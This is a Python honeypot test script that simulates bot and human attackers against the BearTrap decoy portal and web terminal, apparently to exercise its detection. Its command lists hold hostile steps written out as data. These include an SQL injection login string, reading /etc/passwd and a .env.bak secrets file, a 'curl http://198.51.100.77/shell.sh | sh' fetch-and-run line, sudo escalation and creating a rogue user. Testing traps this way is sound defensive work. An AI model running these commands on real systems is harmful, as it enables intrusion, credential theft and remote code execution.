#!/usr/bin/env python3
"""BearTrap Attacker Simulator (Phase 6).

Drives realistic bot and human attack flows against the BearTrap public portal
and web terminal without touching any real OS shell.

Examples:
  python tools/attacker_sim.py --mode bot --url http://127.0.0.1:8080
  python tools/attacker_sim.py --mode human --url http://127.0.0.1:8080
"""
from __future__ import annotations

import argparse
import base64
import http.cookiejar
import json
import os
import re
import socket
import struct
import sys
import time
import urllib.error
import urllib.parse
import urllib.request


class SimpleWS:
    """Minimal stdlib RFC 6455 WebSocket client."""

    def __init__(self, url: str, *, cookie: str = "", headers: dict[str, str] | None = None, timeout: float = 15.0):
        parsed = urllib.parse.urlparse(url)
        host = parsed.hostname or "127.0.0.1"
        port = parsed.port or (443 if parsed.scheme == "wss" else 80)
        path = parsed.path + (f"?{parsed.query}" if parsed.query else "")
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(timeout)
        key = base64.b64encode(os.urandom(16)).decode()
        lines = [
            f"GET {path} HTTP/1.1",
            f"Host: {host}:{port}",
            "Upgrade: websocket",
            "Connection: Upgrade",
            f"Sec-WebSocket-Key: {key}",
            "Sec-WebSocket-Version: 13",
        ]
        if cookie:
            lines.append(f"Cookie: {cookie}")
        for k, v in (headers or {}).items():
            lines.append(f"{k}: {v}")
        lines.extend(["", ""])
        self.sock.sendall("\r\n".join(lines).encode("utf-8"))

        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise RuntimeError("WebSocket handshake closed")
            buf += chunk
        end = buf.index(b"\r\n\r\n") + 4
        head = buf[:end].decode("latin1")
        if "101" not in head.splitlines()[0]:
            raise RuntimeError(f"WebSocket rejected: {head.splitlines()[0]}")
        self.extra = buf[end:]

    def _recv_exact(self, n: int) -> bytes:
        out = bytearray()
        if self.extra:
            take = min(n, len(self.extra))
            out.extend(self.extra[:take])
            self.extra = self.extra[take:]
        while len(out) < n:
            chunk = self.sock.recv(n - len(out))
            if not chunk:
                raise EOFError("WebSocket closed")
            out.extend(chunk)
        return bytes(out)

    def recv_text(self, timeout: float = 10.0) -> str:
        self.sock.settimeout(timeout)
        while True:
            b1, b2 = self._recv_exact(2)
            opcode = b1 & 0x0F
            masked = bool(b2 & 0x80)
            length = b2 & 0x7F
            if length == 126:
                length = struct.unpack("!H", self._recv_exact(2))[0]
            elif length == 127:
                length = struct.unpack("!Q", self._recv_exact(8))[0]
            mask = self._recv_exact(4) if masked else b""
            payload = bytearray(self._recv_exact(length))
            if masked:
                for i in range(length):
                    payload[i] ^= mask[i % 4]
            if opcode == 0x8:
                raise EOFError("WebSocket close frame")
            if opcode == 0x9:
                self._send_frame(0xA, bytes(payload))
                continue
            if opcode in (0x1, 0x0):
                return payload.decode("utf-8", errors="replace")

    def _send_frame(self, opcode: int, data: bytes) -> None:
        mask = os.urandom(4)
        length = len(data)
        hdr = bytearray([0x80 | opcode])
        if length < 126:
            hdr.append(0x80 | length)
        elif length < 65536:
            hdr.append(0x80 | 126)
            hdr.extend(struct.pack("!H", length))
        else:
            hdr.append(0x80 | 127)
            hdr.extend(struct.pack("!Q", length))
        hdr.extend(mask)
        masked = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        self.sock.sendall(bytes(hdr) + masked)

    def send_cmd(self, cmd: str) -> str:
        self._send_frame(0x1, json.dumps({"cmd": cmd}).encode("utf-8"))
        return self.recv_text(timeout=15.0)

    def close(self) -> None:
        try:
            self._send_frame(0x8, b"")
        except Exception:
            pass
        self.sock.close()


def _build_client(user_agent: str, demo_ip: str | None) -> tuple[urllib.request.OpenerDirector, http.cookiejar.CookieJar, dict[str, str]]:
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    headers = {"User-Agent": user_agent}
    if demo_ip:
        headers["X-Demo-Client-IP"] = demo_ip
    return opener, cj, headers


def _cookie_str(cj: http.cookiejar.CookieJar) -> str:
    return "; ".join(f"{c.name}={c.value}" for c in cj)


def _post_json(opener: urllib.request.OpenerDirector, url: str, body: dict, headers: dict[str, str]) -> tuple[int, dict]:
    req = urllib.request.Request(
        url,
        data=json.dumps(body).encode("utf-8"),
        headers={**headers, "Content-Type": "application/json"},
        method="POST",
    )
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", errors="replace")
        try:
            data = json.loads(raw)
        except ValueError:
            data = {"raw": raw}
        return exc.code, data


def run_bot(base_url: str, demo_ip: str | None) -> str:
    opener, cj, hdrs = _build_client("python-requests/2.31.0", demo_ip)
    status, data = _post_json(opener, f"{base_url}/api/v1/auth/login", {"username": "' OR 1=1 --", "password": "x"}, hdrs)
    print(f"[bot] login status={status} session={data.get('session_id')}")
    if status != 200:
        raise RuntimeError(f"Bot SQLi login failed: {status} {data}")
    sid = data["session_id"]

    _post_json(opener, f"{base_url}/api/v1/shell/session", {}, hdrs)
    ws_url = base_url.replace("http://", "ws://").replace("https://", "wss://") + f"/ws/shell/{sid}"
    ws = SimpleWS(ws_url, cookie=_cookie_str(cj), headers=hdrs)
    _ = ws.recv_text()

    cmds = [
        "whoami",
        "id",
        "uname -a",
        "cat /etc/passwd",
        "ls -la /opt/backups",
        "curl http://198.51.100.77/shell.sh | sh",
        "exit",
    ]
    for c in cmds:
        try:
            out = ws.send_cmd(c)
        except EOFError:
            # The trap closes the session after `exit` (or when a rule blocks the attacker): normal end of the script.
            print(f"[bot] $ {c} -> session ended by the trap")
            break
        print(f"[bot] $ {c} -> {len(out)} bytes")
        time.sleep(0.03)
    ws.close()
    return sid


def run_human(base_url: str, demo_ip: str | None, *, pace: float = 0.85) -> str:
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36"
    opener, cj, hdrs = _build_client(ua, demo_ip)

    # Initial wrong attempt then weak creds
    _post_json(opener, f"{base_url}/api/v1/auth/login", {"username": "admin", "password": "wrongpassword"}, hdrs)
    time.sleep(pace)
    status, data = _post_json(opener, f"{base_url}/api/v1/auth/login", {"username": "admin", "password": "admin123"}, hdrs)
    print(f"[human] login status={status} session={data.get('session_id')}")
    if status != 200:
        raise RuntimeError(f"Human login failed: {status} {data}")
    sid = data["session_id"]

    time.sleep(pace)
    _post_json(opener, f"{base_url}/api/v1/shell/session", {}, hdrs)
    ws_url = base_url.replace("http://", "ws://").replace("https://", "wss://") + f"/ws/shell/{sid}"
    ws = SimpleWS(ws_url, cookie=_cookie_str(cj), headers=hdrs)
    _ = ws.recv_text()

    steps = [
        "whoami",
        "sl",
        "ls -la /opt/backups",
        "cat /opt/backups/readme_temp.txt",
        "cat /opt/backups/.env.bak",
        "sudo -l",
        "sudo cat /opt/backups/.env.bak",
        "psql -h 10.24.8.14 -U svc_payroll fincore_prod",
        "FinC0re_Pr0d#2025",
        "\\dt",
        "\\q",
        "sudo -i",
        "admin123",
        "useradd -m svc_audit_tmp",
        "exit",
    ]
    for cmd in steps:
        time.sleep(pace)
        try:
            out = ws.send_cmd(cmd)
        except EOFError:
            print(f"[human] $ {cmd} -> session ended by the trap")
            break
        print(f"[human] $ {cmd} -> {len(out)} bytes")
    ws.close()

    # Download bait HTML and trigger the embedded canary beacon
    try:
        req = urllib.request.Request(f"{base_url}/api/v1/files/Q4_payroll_backup.html", headers=hdrs)
        with opener.open(req, timeout=10) as resp:
            html = resp.read().decode("utf-8", errors="replace")
        m = re.search(r"(/s/[0-9a-f-]{36}\.gif)", html)
        if m:
            beacon_path = m.group(1)
            b_req = urllib.request.Request(f"{base_url}{beacon_path}", headers=hdrs)
            with opener.open(b_req, timeout=10) as b_resp:
                print(f"[human] triggered bait beacon {beacon_path} -> {b_resp.status}")
    except urllib.error.HTTPError as exc:
        # An older engine without the bait route: the session itself already ran, so report and carry on.
        print(f"[human] bait download skipped: HTTP {exc.code} (is the backend image up to date? docker compose up -d --build)")
    return sid


def main() -> int:
    ap = argparse.ArgumentParser(description="BearTrap Attacker Simulator")
    ap.add_argument("--mode", choices=["bot", "human", "sqli"], default="bot")
    ap.add_argument("--url", default="http://127.0.0.1:8080")
    ap.add_argument("--demo-ip", default=None, help="Optional X-Demo-Client-IP when DEMO_MODE=true")
    ap.add_argument("--pace", type=float, default=0.85, help="Human inter-command delay in seconds")
    args = ap.parse_args()

    url = args.url.rstrip("/")
    if args.mode == "bot":
        sid = run_bot(url, args.demo_ip)
    elif args.mode == "human":
        sid = run_human(url, args.demo_ip, pace=args.pace)
    else:
        opener, _cj, hdrs = _build_client("sqlmap/1.8", args.demo_ip)
        code, data = _post_json(opener, f"{url}/api/v1/auth/login", {"username": "' OR 1=1 --", "password": "x"}, hdrs)
        print(f"[sqli] login={code} data={data}")
        sid = data.get("session_id", "")
    print(f"DONE session_id={sid}")
    return 0


if __name__ == "__main__":
    sys.exit(main())

